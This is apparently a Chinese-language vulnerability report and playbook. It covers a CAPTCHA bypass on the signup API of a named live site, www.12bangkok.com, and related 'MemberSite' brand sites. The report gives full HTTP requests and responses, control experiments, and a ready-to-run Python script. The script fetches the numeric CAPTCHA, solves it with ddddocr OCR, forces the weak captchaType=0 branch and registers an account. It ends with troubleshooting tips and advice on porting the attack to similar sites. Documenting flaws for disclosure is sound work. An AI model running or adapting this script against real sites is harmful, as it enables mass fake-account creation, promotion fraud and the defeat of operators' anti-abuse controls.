# MemberSite 注册接口验证码「校验器分支可选」绕过（captchaType=0 数字图形码）

实例：www.12bangkok.com（x-site-id: 101）；同族 MemberSite 系品牌站可平移。

## 0. 前置条件

- 目标为 MemberSite 系站点：前端 Next.js，后端为 `/api/Site/<Controller>/<Action>` 风格（ASP.NET Core），
  多站按 `x-site-id` 头分发；部分路由前置 PerimeterX 风格挑战门（`errorCode:114`）。
- 零账号、零 Cookie、零 Authorization。
- **必须直连出网**（本实例经裸 TCP 通道，`allow_redirects=False`）。录制/改写型 MITM 代理会重写响应体，
  是本类目标最常见的假阴性来源。
- 本地 `pip install ddddocr`（4 位数字图形码，实测 10/10）。
- 串行 ≥2.2s/请求；每条请求带唯一 `cb=<rand>` 防边缘缓存。

## 1. 三步复现

### ① 匿名取图（无会话绑定）

```http
POST /api/Site/GetNumberCaptcha?cb=<rand> HTTP/1.1
Host: <brand-host>
Content-Type: application/json
x-site-id: 101

{"action":"signup"}
```

```
200, 9062~11982B
errorCode: 0
data: {"seconds":180, "picture":"iVBORw0KGgo... (PNG base64)"}
Set-Cookie: （无）
```

要点：**响应不带任何会话句柄**，`picture` 与 `action` 之间无一次性绑定关系 —— 取图与提交可完全解耦。
同一 `action` 连取 5 次无 429、无验证码升级、无 IP 封禁。

### ② OCR

```
base64 解码 picture → PNG
ddddocr(show_ad=False).classification(png) → "8631"
实测 10 次取图 10 次出码：8631 / 9134 / 0945 / 4895 / 7914 / 2696 / 9805 / 4761 / 4514 / 2384
```

### ③ 注册（关键：captchaType=0）

```http
POST /api/Site/SignupV2/1?cb=<rand> HTTP/1.1
Host: <brand-host>
Content-Type: application/json
x-site-id: 101

{
  "userpwd": "<前端同款编码串>",
  "userName": "qaproygo81187",
  "email": "qaproygo81187@mailinator.com",
  "areaCode": "+66",
  "phoneNo": "870813191",
  "currencyId": 2,
  "langId": 1,
  "affCode": "",
  "referralUrl": "https://<brand-host>/th/join",
  "userLang": "th",
  "captchaType": 0,
  "reCaptchaToken": "8631"
}
```

```
200, 142B
{"traceId":"...","errorCode":0,"message":"","rawMessage":""}
Set-Cookie: .EA.Public=<JWT>; .EA.Private=<64B>; domain=.<brand-domain>; secure; samesite=lax; httponly
```

`.EA.Public` 解出 payload：

```json
{"u_lvl":"1","cust_id":"2735720","u_name":"qaproygo81187","Token":"...","iss":"MobileApiServer"}
```

**会话已成立的硬旁证**：紧接一发同通道请求 → `200 / 181B / errorCode 199 "Already Login, will redirect to login"`。

## 2. 决定性对照（必须做齐，否则无法区分「闸门被绕过」与「闸门根本没挂」）

同一份合法全字段 body，唯一变量 = 验证码来源：

| # | 变体 | 结果 | 判读 |
|---|------|------|------|
| A | 不含 captchaType / reCaptchaToken | 200 / 214B / **1112** "Captcha code mismatch" | 闸门存在 |
| B | captchaType=2（现网配置的 Turnstile）+ 随机 30 位 token | 200 / 214B / **1112** | Turnstile 分支被真实校验 |
| C | captchaType=2 + 省略 / 空串 | 200 / 214B / 1112 | 无「字段不传就跳过」 |
| D | captchaType=1 | 200 / 269B / **9000** | Google 校验器未配置，异常即拒（未 fail-open） |
| E | captchaType=0 + **随机**码 | **403 / 0B**，带 `x-middleware-rewrite` | type=0 分支对错码直接拒绝（与 CDN 边缘 403 是两层） |
| F | captchaType=0 + **OCR 码** | 200 / 142B / **0** + Set-Cookie | ★ 成功 |

结论：验证码校验是**无条件执行**的；漏洞根因是**服务端同时接受多条校验器分支（type=0 数字图形码 / type=1 Google / type=2 Turnstile），而客户端可自选分支**，配置声明 Turnstile 也拦不住 —— 攻击者只要挑走那条「可自动化」的分支并正确供码。

## 3. 一键脚本

```python
import base64, json, random, string
import requests, ddddocr

H   = "https://<brand-host>"
SID = "101"
S   = requests.Session(); S.trust_env = False          # 必须直连
UA  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDR = {"User-Agent": UA, "Content-Type": "application/json", "x-site-id": SID,
       "Origin": H, "Referer": H + "/th/join"}

cb = lambda: f"{random.randint(10**18, 10**19 - 1)}"

# 1) 取图
r = S.post(f"{H}/api/Site/GetNumberCaptcha?cb={cb()}", headers=HDR,
           data=json.dumps({"action": "signup"}), timeout=20)
png = base64.b64decode(r.json()["data"]["picture"])
open("cap.png", "wb").write(png)

# 2) OCR
code = ddddocr.DdddOcr(show_ad=False).classification(png)
print("captcha =", code)

# 3) 注册（captchaType=0 = Number 分支）
u = "qa" + "".join(random.choices(string.ascii_lowercase + string.digits, k=9))
body = {"userpwd": base64.b64encode(b"<PASSWORD>").decode(), "userName": u,
        "email": u + "@mailinator.com", "areaCode": "+66",
        "phoneNo": "8" + "".join(random.choices(string.digits, k=8)),
        "currencyId": 2, "langId": 1, "affCode": "",
        "referralUrl": H + "/th/join", "userLang": "th",
        "captchaType": 0, "reCaptchaToken": code}
r = S.post(f"{H}/api/Site/SignupV2/1?cb={cb()}", headers=HDR,
           data=json.dumps(body), timeout=25, allow_redirects=False)
print(r.status_code, len(r.content), r.text[:200])
print(r.headers.get("set-cookie"))
```

## 4. 判据（缺一不可）

1. `SignupV2` 返回 `errorCode: 0` 且 **142B** 级短响应；
2. 响应头出现 `.EA.Public` + `.EA.Private` 双 Cookie（`httponly; secure; samesite=lax`）；
3. `.EA.Public` 解出的 JWT payload 含 `cust_id` / `u_lvl` / `iss: MobileApiServer`；
4. 补一发同通道请求得到 `errorCode 199 "Already Login"` —— 排除「只是伪造/回显了成功」；
5. 对照实验 A/B/D/E 全部失败、只有 F 成功 —— 证明是「分支可选」而非「没校验」。

## 5. 失败时的常见原因

| 现象 | 原因 |
|------|------|
| 214B / errorCode 1112 | `captchaType` 漏传或被代理改写；码已过期（`seconds:180`）；`reCaptchaToken` 位置/类型不对 |
| 196B / errorCode 1160 "Phone Format is wrong." | `areaCode` 未带加号；必须是 `"+66"` + 9 位本地号（前端 dropdown 值即 `+66`） |
| 403 / 0B + `x-middleware-rewrite` | type=0 分支收到错码，被中间件层直接拒（不是 CDN 边缘 403） |
| 269B / errorCode 9000 | 用了 `captchaType=1`（Google 校验器未配置，必拒） |
| 301 → 另一个品牌域 | 出口落错 POP，属信道伪影，按重试处理、不要计为阴性 |
| 全程 1112/114 且大小恒定 | 走了会改写响应的 MITM 代理，换直连通道重跑 |
| `userpwd` 被拒 | 该字段需按前端 JS 的编码方式生成（本实例为 base64 形态、非明文）；未做对照实验，失败先比对前端 bundle |

## 6. 影响与边界

- 任意匿名者可在零凭据下「取图 → OCR → 提交」全自动批量创建真实账号（`cust_id` 单调递增），
  并立即获得完整服务器会话；Turnstile 反自动化防线的存在意义被完全抵消。
- 危害落点：刷号 / 新人优惠薅取 / 风控数据污染 / 为后续账户面攻击提供批量正常账号。
- 本次仅创建 1 个自控账号（`cust_id 2735720`，regTime 2026-11-12T23:24:20Z），**未做批量**；
  定级依据是「防线完全失效 + 可自动化」，而非已造成的大规模损害。
- 同类站平移要点：先打 `GetNumberCaptcha` 判是否存在 `type=0` 可自动化分支，再用 4 组对照确认闸门真实执行。